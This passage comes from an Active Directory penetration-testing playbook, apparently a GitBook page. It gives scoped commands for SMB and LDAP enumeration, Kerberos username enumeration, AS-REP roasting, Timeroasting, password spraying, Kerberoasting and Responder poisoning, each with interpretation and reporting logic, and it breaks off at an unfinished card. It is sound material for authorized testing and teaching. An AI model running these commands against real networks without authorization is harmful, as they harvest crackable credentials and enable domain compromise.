* positional `host` — DNS/DC hostname, IP or LDAP connection target used by `dnstool.py`.
* `-u/--user` — `DOMAIN\username` authentication identity.
* `-p/--password` — password or supported LM:NTLM material; omit when interactive prompting is preferable.
* `--zone` — zone to inspect when it differs from the automatically selected current-domain zone.
* `-r/--record` — target record FQDN.
* `-a/--action` — `query`, `add`, `modify`, `remove`, `resurrect` or `ldapdelete` in current krbrelayx source.
* `-d/--data` — address written for an A record.
* `-dc-ip` — explicit DC address when name resolution and LDAP routing differ.
* `-dns-ip` — DNS server used for DNS-side serial/query operations.

**Interpretation**

A successful controlled write proves that the principal can influence name resolution in the tested DNS partition/zone. The next question is not “can I write DNS?” but **which security boundary can that write cross?** Map clients/services that resolve the affected name and whether the record can redirect authentication into an approved relay/capture path.

**If unsuccessful**

Failure to create/modify the test node means this principal did not prove a DNS-write primitive at that location. Do not infer that every DNS node is protected; ACLs may differ between existing nodes, zones and partitions.

**Additional evidence**

* principal and SID
* DNS partition/zone
* exact record DN/FQDN
* original state
* temporary record value
* create/modify result
* cleanup result
* affected resolution path, if any

**Finding logic**

Authenticated ability to create ordinary dynamic records can be normal depending on deployment. Promote it only when permissions are broader than intended or when a controlled record can materially redirect a sensitive service/authentication path.

**Next**

* [AD-NTLM-04](active-directory-penetration-testing-playbook.md#ad-ntlm-04) — determine whether the redirected authentication has a compatible relay destination
* [AD-NTLM-05](active-directory-penetration-testing-playbook.md#ad-ntlm-05) — validate LDAP/LDAPS relay protections
* [AD-BH-02](active-directory-penetration-testing-playbook.md#ad-bh-02) — record the DNS primitive as a manually validated edge/path

**Alternative branch**

* Continue SMB/LDAP/Kerberos discovery

**Reference**

* krbrelayx `dnstool.py` current source: AD-integrated DNS interaction through LDAP.

### 4. SMB posture and anonymous access <a href="#id-4-smb-posture-and-anonymous-access" id="id-4-smb-posture-and-anonymous-access"></a>

#### AD-SMB-01 — SMB metadata, signing and SMBv1 <a href="#ad-smb-01-smb-metadata-signing-and-smbv1" id="ad-smb-01-smb-metadata-signing-and-smbv1"></a>

**Status:** `CURRENT`

**Entry state:** S0–S1\
**Result type:** `PRIMITIVE`\
**Risk of execution:** `LOW`

**Goal**

Determine SMB dialect, signing posture, hostname/domain metadata and identify relay candidates.

**Prerequisites**

Reachable SMB targets from the scoped asset list.

**Commands**

_NetExec SMB inventory_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc smb '&#x3C;CIDR>'
</code></pre></td></tr></tbody></table>

_Signing candidate list_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc smb '&#x3C;CIDR>' --gen-relay-list evidence/relay/smb.txt
</code></pre></td></tr></tbody></table>

_Nmap SMB protocols_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nmap -Pn -p445 --script smb-protocols,smb2-security-mode '&#x3C;CIDR>' -oA evidence/smb/posture
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter          | Meaning                                                                        |
| ------------------ | ------------------------------------------------------------------------------ |
| smb                | Select the NetExec SMB protocol.                                               |
| –gen-relay-list    | Write hosts whose SMB signing posture makes them potential NTLM relay targets. |
| smb2-security-mode | Nmap NSE check for SMB2 signing configuration.                                 |

**Interpretation**

SMB signing not required creates a **relay target candidate**, not an exploit by itself. SMBv1 or obsolete dialects create separate legacy-risk leads.

**If unsuccessful**

Signing required blocks ordinary SMB-to-SMB NTLM relay to that server. It does not rule out HTTP, LDAP, AD CS, MSSQL or other relay paths.

**Additional evidence**

* host/IP
* Windows/build info
* domain/workgroup
* SMB dialect
* signing state
* SMBv1 state

**Finding logic**

SMB signing not required is commonly reportable when NTLM is in use and relay impact is credible. Demonstrated relay materially strengthens severity.

**Next**

* [AD-NTLM-04](active-directory-penetration-testing-playbook.md#ad-ntlm-04) — build relay target sets
* [AD-NTLM-02](active-directory-penetration-testing-playbook.md#ad-ntlm-02)/03 — find/coerce an authentication source

**Alternative branch**

* Continue HTTP/LDAP/AD CS relay posture
* Continue authenticated enumeration

#### AD-SMB-02 — Anonymous, null-session and guest share access <a href="#ad-smb-02-anonymous-null-session-and-guest-share-access" id="ad-smb-02-anonymous-null-session-and-guest-share-access"></a>

**Status:** `CURRENT`

**Entry state:** S0–S1\
**Result type:** `ACCESS`\
**Risk of execution:** `LOW`

**Goal**

Determine whether SMB exposes shares, files, users or RPC information without a valid domain credential.

**Prerequisites**

Reachable SMB service; distinguish null authentication from guest mapping in the returned identity.

**Commands**

_Anonymous listing_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>smbclient -U '%' -N -L '//&#x3C;target>/'
</code></pre></td></tr></tbody></table>

_NetExec null auth_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc smb '&#x3C;target>' -u '' -p '' --shares --no-write-check
</code></pre></td></tr></tbody></table>

_Guest-style validation_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc smb '&#x3C;target>' -u guest -p '' --shares --no-write-check
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter | Meaning                                                                |
| --------- | ---------------------------------------------------------------------- |
| -N        | Do not prompt for a password in smbclient.                             |
| -L        | List services/shares on the server.                                    |
| –shares   | Enumerate share access; –no-write-check skips active write validation. |

**Interpretation**

Record exactly which identity the server mapped the session to and which shares/files are readable or writable. Anonymous read of sensitive data or anonymous write usually becomes a finding.

**If unsuccessful**

No anonymous access. Do not stop SMB testing; repeat with each obtained credential.

**Next**

* Search readable shares for deployment/configuration/credential material
* If writable, assess whether the share participates in user/admin workflows before attempting any write-based coercion

**Alternative branch**

* [AD-LDAP-01](active-directory-penetration-testing-playbook.md#ad-ldap-01) — anonymous LDAP
* [AD-KRB-01](active-directory-penetration-testing-playbook.md#ad-krb-01) — Kerberos username enumeration

### 5. LDAP and directory baseline <a href="#id-5-ldap-and-directory-baseline" id="id-5-ldap-and-directory-baseline"></a>

#### AD-LDAP-01 — RootDSE and anonymous LDAP bind <a href="#ad-ldap-01-rootdse-and-anonymous-ldap-bind" id="ad-ldap-01-rootdse-and-anonymous-ldap-bind"></a>

**Status:** `CURRENT`

**Entry state:** S1\
**Result type:** `INFORMATION`\
**Risk of execution:** `LOW`

**Goal**

Learn naming contexts and determine whether useful directory data is exposed anonymously.

**Prerequisites**

DC LDAP endpoint; derive the domain base DN from RootDSE before the subtree query.

**Commands**

_RootDSE_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>ldapsearch -x -H 'ldap://&#x3C;dc_fqdn>' -s base -b "" namingContexts defaultNamingContext rootDomainNamingContext dnsHostName supportedCapabilities
</code></pre></td></tr></tbody></table>

_Anonymous domain query_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>ldapsearch -x -H 'ldap://&#x3C;dc_fqdn>' -b "&#x3C;base_dn>" "(objectClass=user)" sAMAccountName
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter | Meaning                                       |
| --------- | --------------------------------------------- |
| -x        | Use simple authentication rather than SASL.   |
| -H        | LDAP URI.                                     |
| -s base   | Search only the base object.                  |
| -b        | Search base DN; empty string selects RootDSE. |

**Interpretation**

RootDSE normally exposes discovery metadata. If anonymous bind can enumerate domain objects/attributes beyond expected RootDSE data, capture the exact scope and sensitivity.

**If unsuccessful**

Anonymous directory search is blocked as expected; keep RootDSE discovery data and return with credentials.

**Finding logic**

RootDSE metadata alone is not a finding. Anonymous access to users/groups/attributes or sensitive objects may be.

**Next**

* Derive `<base_dn>` and forest root
* [AD-LDAP-02](active-directory-penetration-testing-playbook.md#ad-ldap-02) — authenticated directory inventory when credentials exist

**Alternative branch**

* [AD-KRB-01](active-directory-penetration-testing-playbook.md#ad-krb-01) — Kerberos username validation
* [AD-SMB-02](active-directory-penetration-testing-playbook.md#ad-smb-02) — RPC/SMB anonymous paths

#### AD-LDAP-02 — Authenticated users, groups, computers and privileged groups <a href="#ad-ldap-02-authenticated-users-groups-computers-and-privileged-groups" id="ad-ldap-02-authenticated-users-groups-computers-and-privileged-groups"></a>

**Status:** `CURRENT`

**Entry state:** S4\
**Result type:** `INFORMATION`\
**Risk of execution:** `LOW`

**Goal**

Build a clean identity/object inventory before chasing individual attack techniques.

**Prerequisites**

Valid domain identity, domain base DN and a working authenticated LDAP channel.

**Commands**

_NetExec LDAP users_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc ldap '&#x3C;dc_fqdn>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>' --users
</code></pre></td></tr></tbody></table>

_Active users_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc ldap '&#x3C;dc_fqdn>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>' --active-users
</code></pre></td></tr></tbody></table>

_LDAP search_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>ldapsearch -LLL -x -H 'ldaps://&#x3C;dc_fqdn>' -D "&#x3C;user>@&#x3C;domain>" -W -E pr=1000/noprompt -b "&#x3C;base_dn>" "(&#x26;(objectCategory=person)(objectClass=user))" sAMAccountName userAccountControl memberOf servicePrincipalName pwdLastSet lastLogonTimestamp
</code></pre></td></tr></tbody></table>

The example uses paged results (`-E pr=1000/noprompt`) to avoid mistaking the first server-limited page for a complete inventory. `lastLogonTimestamp` is replicated with update lag; it is not an exact last-logon timestamp. `memberOf` alone is not a complete effective group-token expansion.

**Parameters**

| Parameter     | Meaning                                                               |
| ------------- | --------------------------------------------------------------------- |
| –users        | Enumerate directory users.                                            |
| –active-users | Filter NetExec LDAP user enumeration to enabled accounts.             |
| -D            | Bind identity for ldapsearch.                                         |
| -W            | Prompt for bind password rather than embedding it in command history. |
| -LLL          | Suppress LDAP comments/version noise.                                 |

**Interpretation**

Creates the identity inventory used by password policy, Kerberoasting, delegation, ACL, stale-account and privilege analysis.

**If unsuccessful**

Authentication/LDAP failure must be distinguished from permissions, channel binding, signing, DNS and clock issues.

**Next**

* [AD-KRB-04](active-directory-penetration-testing-playbook.md#ad-krb-04) — Kerberoasting
* [AD-BH-01](active-directory-penetration-testing-playbook.md#ad-bh-01) — graph collection
* [AD-ACL-01](active-directory-penetration-testing-playbook.md#ad-acl-01) — ACL analysis
* [AD-DELEG-01](active-directory-penetration-testing-playbook.md#ad-deleg-01) — delegation inventory

**Alternative branch**

* Validate credential independently over SMB/Kerberos
* Try LDAPS where policy requires it
* Check time/DNS and LDAP signing/channel-binding requirements

### 6. Kerberos discovery and credential acquisition <a href="#id-6-kerberos-discovery-and-credential-acquisition" id="id-6-kerberos-discovery-and-credential-acquisition"></a>

#### AD-KRB-01 — Username enumeration through Kerberos pre-authentication behavior <a href="#ad-krb-01-username-enumeration-through-kerberos-pre-authentication-behavior" id="ad-krb-01-username-enumeration-through-kerberos-pre-authentication-behavior"></a>

**Status:** `CURRENT`

**Entry state:** S1\
**Result type:** `INFORMATION`\
**Risk of execution:** `LOW`

**Goal**

Validate candidate usernames without requiring passwords, using KDC response differences.

**Prerequisites**

Correct Kerberos realm, reachable KDC and a scoped username candidate list.

**Commands**

_Kerbrute_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>kerbrute userenum -d '&#x3C;domain>' --dc '&#x3C;dc_fqdn>' --safe -o evidence/kerberos/userenum.log users.txt
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter    | Meaning                                                         |
| ------------ | --------------------------------------------------------------- |
| userenum     | Enumerate valid principals using Kerberos responses.            |
| -d / –domain | Full AD DNS domain.                                             |
| –dc          | KDC/DC to target; using the FQDN avoids ambiguous DNS behavior. |
| –safe        | Abort if Kerbrute observes a locked account.                    |
| -o / –output | Write a log file.                                               |

**Interpretation**

A KDC response consistent with an existing principal makes the username valid for subsequent AS-REP checks, policy analysis and carefully governed authentication testing.

**If unsuccessful**

A rejected candidate is removed from the active username list. Large negative rates may indicate wrong realm/domain naming.

**Finding logic**

Username enumeration is usually a supporting observation rather than a standalone high-severity finding.

**Next**

* [AD-KRB-02](active-directory-penetration-testing-playbook.md#ad-krb-02) — AS-REP roasting
* [AD-PASS-01](active-directory-penetration-testing-playbook.md#ad-pass-01) — password/lockout policy

**Alternative branch**

* Generate candidates from naming conventions, SMB/RPC, email-format OSINT permitted by scope, or directory data if another credential exists

**Reference**

* [https://github.com/ropnop/kerbrute](https://github.com/ropnop/kerbrute)

#### AD-KRB-02 — AS-REP roasting <a href="#ad-krb-02-as-rep-roasting" id="ad-krb-02-as-rep-roasting"></a>

**Status:** `CURRENT`

**Entry state:** S1–S2; S4 for authenticated discovery\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `LOW`

**Goal**

Identify users for which Kerberos pre-authentication is disabled and retrieve crackable AS-REP material.

**Prerequisites**

Reachable KDC and candidate usernames; the target account must not require Kerberos pre-authentication.

**Commands**

_Impacket with user list_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-GetNPUsers '&#x3C;domain>/' -dc-ip '&#x3C;dc_ip>' -usersfile users.txt -no-pass -request -format hashcat -outputfile evidence/kerberos/asrep.hashes
</code></pre></td></tr></tbody></table>

_NetExec_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc ldap '&#x3C;dc_fqdn>' -d '&#x3C;domain>' -u '&#x3C;user_or_list>' -p '&#x3C;password_or_empty>' --asreproast evidence/kerberos/asrep.hashes
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter       | Meaning                                         |
| --------------- | ----------------------------------------------- |
| -usersfile      | Test principals from a file.                    |
| -no-pass        | Do not request an interactive password.         |
| -request        | Request AS-REP material for roastable accounts. |
| -format hashcat | Emit hashcat-compatible format.                 |
| -outputfile     | Write recovered AS-REP strings to file.         |

**Interpretation**

An AS-REP hash is **credential material**, not yet a password. Preserve it, record the principal and crack only within the agreed password-audit scope.

**If unsuccessful**

No tested account had the required pre-authentication condition, or enumeration method/permissions were insufficient.

**Finding logic**

An account configured without Kerberos pre-authentication is normally reportable, especially when crackable credentials are demonstrated.

**Next**

* [AD-CRACK-01](active-directory-penetration-testing-playbook.md#ad-crack-01) — offline cracking
* If cracked: validate credential and enter S3/S4

**Alternative branch**

* [AD-PASS-01](active-directory-penetration-testing-playbook.md#ad-pass-01) — policy and governed spray
* If credentials later exist: [AD-KRB-04](active-directory-penetration-testing-playbook.md#ad-krb-04) — Kerberoasting

**Reference**

* [https://github.com/fortra/impacket](https://github.com/fortra/impacket)

#### AD-KRB-03 — Timeroasting computer and trust accounts <a href="#ad-krb-03-timeroasting-computer-and-trust-accounts" id="ad-krb-03-timeroasting-computer-and-trust-accounts"></a>

**Status:** `CURRENT`

**Entry state:** S1\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `LOW`

**Goal**

Use the authenticated Windows NTP mechanism exposed by a Domain Controller to request crackable material for computer or trust accounts that use weak/non-random passwords. This path does not require a domain credential.

**Prerequisites**

DC UDP/123 reachability and a bounded RID/rate/time budget. No domain credential is required.

**Commands**

_Collect MS-SNTP material by RID enumeration_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>python3 timeroast.py -o evidence/kerberos/timeroast.hashes '&#x3C;dc_fqdn_or_ip>'
</code></pre></td></tr></tbody></table>

_Offline cracking_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>hashcat -m 31300 --username evidence/kerberos/timeroast.hashes '&#x3C;wordlist>'
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter     | Meaning                                                                                             |
| ------------- | --------------------------------------------------------------------------------------------------- |
| -o / –out     | Write collected Timeroast output to a file.                                                         |
| -r / –rids    | Restrict RID values when the installed Timeroast version supports explicit RID selection.           |
| -a / –rate    | Control request rate; keep it inside the approved load envelope.                                    |
| -t / –timeout | Stop after this many seconds without receiving an NTP response; not a per-request timeout.          |
| -m 31300      | Hashcat MS SNTP mode.                                                                               |
| –username     | Parse and ignore the RID prefix for hashing; retain the original RID-to-account mapping separately. |

**Interpretation**

A `$sntp-ms$...` result is offline-crackable credential material for a computer or trust account. It is not a plaintext password and does not imply the account uses a weak password; the security impact appears when the material is cracked or when weak machine/trust-account password management is otherwise demonstrated.

**If unsuccessful**

No usable response was collected for the tested RIDs/service path. This does not prove every machine or trust account has a strong password.

**Additional evidence**

* DC/FQDN and IP
* RID/account mapping where known
* `$sntp-ms$...` artifact
* collection rate/tool version
* cracking result and effort

**Finding logic**

Timeroasting capability by itself is a protocol property. Report weak/default/non-random machine or trust-account passwords when cleartext recovery or equivalent evidence proves the account secret is weak.

**Next**

* [AD-CRACK-01](active-directory-penetration-testing-playbook.md#ad-crack-01) with Hashcat mode 31300.
* If cracked: [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01) and map the machine/trust account’s actual rights.

**Alternative branch**

* Continue AS-REP, policy/spray, anonymous and relay/coercion branches.

**Reference**

* [https://github.com/bvcyber/Timeroast](https://github.com/bvcyber/Timeroast)

#### AD-PASS-01 — Password and lockout policy before authentication testing <a href="#ad-pass-01-password-and-lockout-policy-before-authentication-testing" id="ad-pass-01-password-and-lockout-policy-before-authentication-testing"></a>

**Status:** `CURRENT`

**Entry state:** S3–S4\
**Result type:** `INFORMATION`\
**Risk of execution:** `LOW`

**Goal**

Determine lockout threshold/window, minimum length, history and fine-grained password policies before any spray.

**Prerequisites**

A readable domain policy and, where used, the resultant fine-grained policy for each tested identity; request policy from the owner if unavailable.

**Commands**

_NetExec domain policy_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc smb '&#x3C;dc_fqdn>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>' --pass-pol
</code></pre></td></tr></tbody></table>

_PowerShell domain policy_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-ADDefaultDomainPasswordPolicy
</code></pre></td></tr></tbody></table>

_Fine-grained policies_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-ADFineGrainedPasswordPolicy -Filter *
</code></pre></td></tr></tbody></table>

_Resolve the policy applied to a particular user_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-ADUserResultantPasswordPolicy -Identity '&#x3C;user>'
</code></pre></td></tr></tbody></table>

No returned PSO means the default domain policy applies only after successful query and confirmed absence of a resultant fine-grained policy. Permission/query errors are not that result. Coordinate the attempt budget with other testers; a delay alone does not establish a safe cadence.

**Parameters**

| Parameter  | Meaning                                                            |
| ---------- | ------------------------------------------------------------------ |
| –pass-pol  | Query domain password/lockout policy over supported AD interfaces. |
| -Filter \* | Return all fine-grained password-policy objects.                   |

**Interpretation**

You now have the safety envelope needed to decide whether spraying is permissible and at what cadence. Fine-grained policies mean one global threshold is not sufficient.

**If unsuccessful**

If policy cannot be read, do not guess a spray cadence. Obtain policy through another approved method or skip spraying.

**Finding logic**

Weak password/lockout policy can be reportable independently; do not infer password quality solely from policy.

**Next**

* [AD-PASS-02](active-directory-penetration-testing-playbook.md#ad-pass-02) — lockout-aware spray only if explicitly permitted

**Alternative branch**

* Skip spray; continue AS-REP, anonymous access, poisoning/coercion or credential exposure paths

#### AD-PASS-02 — Lockout-aware Kerberos password spray <a href="#ad-pass-02-lockout-aware-kerberos-password-spray" id="ad-pass-02-lockout-aware-kerberos-password-spray"></a>

**Status:** `CURRENT`

**Entry state:** S2 plus known policy\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `MEDIUM`

**Goal**

Test a very small approved set of passwords across validated accounts without vertical brute-force behavior.

**Prerequisites**

Validated users, resultant lockout policies, excluded identities and a coordinated attempt budget. Account for other operators and existing failed attempts; `--safe` reacts to observed lockout and cannot guarantee prevention.

**Commands**

_Kerbrute spray_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>kerbrute passwordspray -d '&#x3C;domain>' --dc '&#x3C;dc_fqdn>' --safe --delay '&#x3C;ms>' users.txt '&#x3C;password>'
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter     | Meaning                                                                 |
| ------------- | ----------------------------------------------------------------------- |
| passwordspray | Test one password against many users.                                   |
| –safe         | Abort when a lockout condition is observed.                             |
| –delay        | Delay in milliseconds; Kerbrute uses a single thread when delay is set. |

**Interpretation**

A valid login is a reusable credential. Stop testing that identity unnecessarily; record it and begin authenticated enumeration.

**If unsuccessful**

Record a protected reference to the tested password and the timestamp so the attempt is not repeated inside the observation window. Keep the cleartext out of ordinary notes.

**Finding logic**

A weak or default password demonstrated on a domain account is reportable. Multiple affected users may indicate systemic password hygiene failure.

**Next**

* Validate credential over the minimum necessary protocol
* [AD-LDAP-02](active-directory-penetration-testing-playbook.md#ad-ldap-02) and [AD-BH-01](active-directory-penetration-testing-playbook.md#ad-bh-01)

**Alternative branch**

* Reconcile the agreed attempt budget and observation/reset window before any further spray; do not assume a fixed delay guarantees safety
* Continue independent non-password branches

**Operational notes**

* Do not use username==password or seasonal/common-password testing unless explicitly authorized.
* Kerbrute documentation warns that failed pre-authentication attempts can contribute to lockout.

**Reference**

* [https://github.com/ropnop/kerbrute](https://github.com/ropnop/kerbrute)

#### AD-KRB-04 — Kerberoasting <a href="#ad-krb-04-kerberoasting" id="ad-krb-04-kerberoasting"></a>

**Status:** `CURRENT`

**Entry state:** S4\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `LOW`

**Goal**

Find service accounts with SPNs and request service tickets suitable for offline password-strength analysis.

**Prerequisites**

Valid domain identity and reachable LDAP/KDC; identify service accounts and encryption types before choosing a cracking mode.

**Commands**

_Impacket_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-GetUserSPNs '&#x3C;domain>/&#x3C;user>' -dc-ip '&#x3C;dc_ip>' -request -outputfile evidence/kerberos/tgs.hashes
</code></pre></td></tr></tbody></table>

_Rubeus Windows_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Rubeus.exe kerberoast /outfile:tgs.hashes
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter   | Meaning                                      |
| ----------- | -------------------------------------------- |
| -request    | Request service tickets for discovered SPNs. |
| -outputfile | Save roastable TGS data.                     |
| /outfile    | Rubeus output file for ticket hashes.        |

**Interpretation**

A `$krb5tgs$...` value is credential material. Prioritize privileged/service-critical principals, old passwords and RC4-capable paths while respecting cracking scope.

**If unsuccessful**

No roastable SPN users were discovered through this credential/context; continue ACL, delegation, AD CS and shares.

**Finding logic**

A service account merely having an SPN is normal. Report weak service-account passwords, excessive privilege, avoidable RC4 exposure or demonstrated compromise path.

**Next**

* [AD-CRACK-01](active-directory-penetration-testing-playbook.md#ad-crack-01) — offline cracking
* If cracked: validate and re-run BloodHound/privilege mapping as the service account

**Reference**

* [https://github.com/fortra/impacket](https://github.com/fortra/impacket)

#### AD-KRB-05 — Service-ticket requests through a no-preauthentication account <a href="#ad-krb-05-service-ticket-requests-through-a-no-preauthentication-account" id="ad-krb-05-service-ticket-requests-through-a-no-preauthentication-account"></a>

**Status:** `CURRENT`

**Entry state:** S2 with a confirmed no-preauthentication account

**Result type:** `CREDENTIAL`

**Risk of execution:** `LOW` with a bounded candidate list

**Prerequisites**

A known account that does not require pre-authentication, a reachable KDC and a scoped list of candidate service-account names. This is a separate branch from ordinary authenticated Kerberoasting; it is not available from an arbitrary valid username.

**Command — Impacket 0.13.1**

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-GetUserSPNs -no-preauth '&#x3C;asrep_user>' -usersfile 'service-users.txt' -dc-host '&#x3C;dc_fqdn>' -dc-ip '&#x3C;dc_ip>' -no-pass -outputfile 'evidence/kerberos/no-preauth-tgs.hashes' '&#x3C;domain>/'
</code></pre></td></tr></tbody></table>

`-no-preauth` selects the account enabling this flow. `-usersfile` supplies service-account candidates; it does not enumerate the directory. Record returned material by account and encryption type, then use [AD-CRACK-01](active-directory-penetration-testing-playbook.md#ad-crack-01). Failure for one candidate is not proof that the domain has no service accounts or that standard authenticated Kerberoasting is prevented.

**Reference:** [GetUserSPNs source, 0.13.1](https://github.com/fortra/impacket/blob/impacket_0_13_1/examples/GetUserSPNs.py)

#### AD-KRB-06 — AS-REQ preauthentication material in an authorized capture <a href="#ad-krb-06-as-req-preauthentication-material-in-an-authorized-capture" id="ad-krb-06-as-req-preauthentication-material-in-an-authorized-capture"></a>

**Status:** `CURRENT`

**Entry state:** Scoped network capture or authorized observation point

**Result type:** `CANDIDATE`

**Risk of execution:** `LOW` for offline inspection

**Procedure**

1. Open the authorized PCAP in Wireshark and filter `kerberos.msg_type == 10` for AS-REQ traffic.
2. Inspect preauthentication data. PA-ENC-TIMESTAMP material is a different artifact from a roastable AS-REP response; record the account, realm, encryption type, frame and capture point.
3. If an offline audit is required, use a reviewed converter supporting that exact preauthentication/encryption format and compare its output against the installed cracker’s example hashes. Do not assign AS-REP mode 18200 to AS-REQ material by name similarity.
4. Preserve conversion provenance and route any recovered password through [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01).

Packet visibility is a prerequisite. Switched-network placement, protected Kerberos transport or a capture outside the authentication path may yield no material. This card does not require creating an ARP/DHCP MITM and does not establish a vulnerability merely because encrypted preauthentication is observable.

**Reference:** [Wireshark Kerberos fields](https://www.wireshark.org/docs/dfref/k/kerberos.html)

### 7. Name-resolution poisoning, capture and coercion <a href="#id-7-name-resolution-poisoning-capture-and-coercion" id="id-7-name-resolution-poisoning-capture-and-coercion"></a>

#### AD-NTLM-01 — Passive LLMNR/NBT-NS/mDNS observation <a href="#ad-ntlm-01-passive-llmnr-nbt-ns-mdns-observation" id="ad-ntlm-01-passive-llmnr-nbt-ns-mdns-observation"></a>

**Status:** `CURRENT`

**Entry state:** S0\
**Result type:** `INFORMATION`\
**Risk of execution:** `LOW`

**Goal**

Determine whether broadcast/multicast name-resolution fallback exists before actively poisoning it.

**Prerequisites**

An interface on the relevant segment and privileges to bind the listener. Analyze mode suppresses poisoning responses; do not assume every configured listener is disabled.

**Commands**

_Responder analyze mode_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>sudo python3 Responder.py -I '&#x3C;interface>' -A -v
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter     | Meaning                                  |
| ------------- | ---------------------------------------- |
| -I            | Interface on which Responder listens.    |
| -A / –analyze | Observe requests without answering them. |

**Interpretation**

Observed fallback name-resolution requests show that poisoning may be technically possible; record request names and source hosts.

**If unsuccessful**

No traffic during the observation window does not prove the protocols are disabled; usage is event dependent.

**Finding logic**

Passive observation alone is not a finding. Enabled LLMNR/NBT-NS combined with exploitable captured authentication supports a stronger finding.

**Next**

* If active poisoning is in scope: [AD-NTLM-02](active-directory-penetration-testing-playbook.md#ad-ntlm-02)
* Identify whether sources are privileged/admin workstations or servers

**Alternative branch**

* Move to explicit coercion checks rather than waiting indefinitely

**Adjacent MITM branches**

For ARP or DHCPv6-based redirection, first document the segment, IPv6/DHCP/DNS roles and whether the observation point can see the relevant traffic. Confirm the compatible relay destination before selecting an active redirection method. These methods change network behavior and are not interchangeable with Responder analyze mode. This playbook covers the prerequisite/relay decision; implementation-specific active ARP/DHCPv6 procedures remain external specialist workflows in Appendix D.

**Reference**

* [https://github.com/lgandx/Responder](https://github.com/lgandx/Responder)

#### AD-NTLM-02 — Active name-resolution poisoning and NTLM capture <a href="#ad-ntlm-02-active-name-resolution-poisoning-and-ntlm-capture" id="ad-ntlm-02-active-name-resolution-poisoning-and-ntlm-capture"></a>

**Status:** `CURRENT`

**Entry state:** S0–S1\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `MEDIUM`

**Goal**

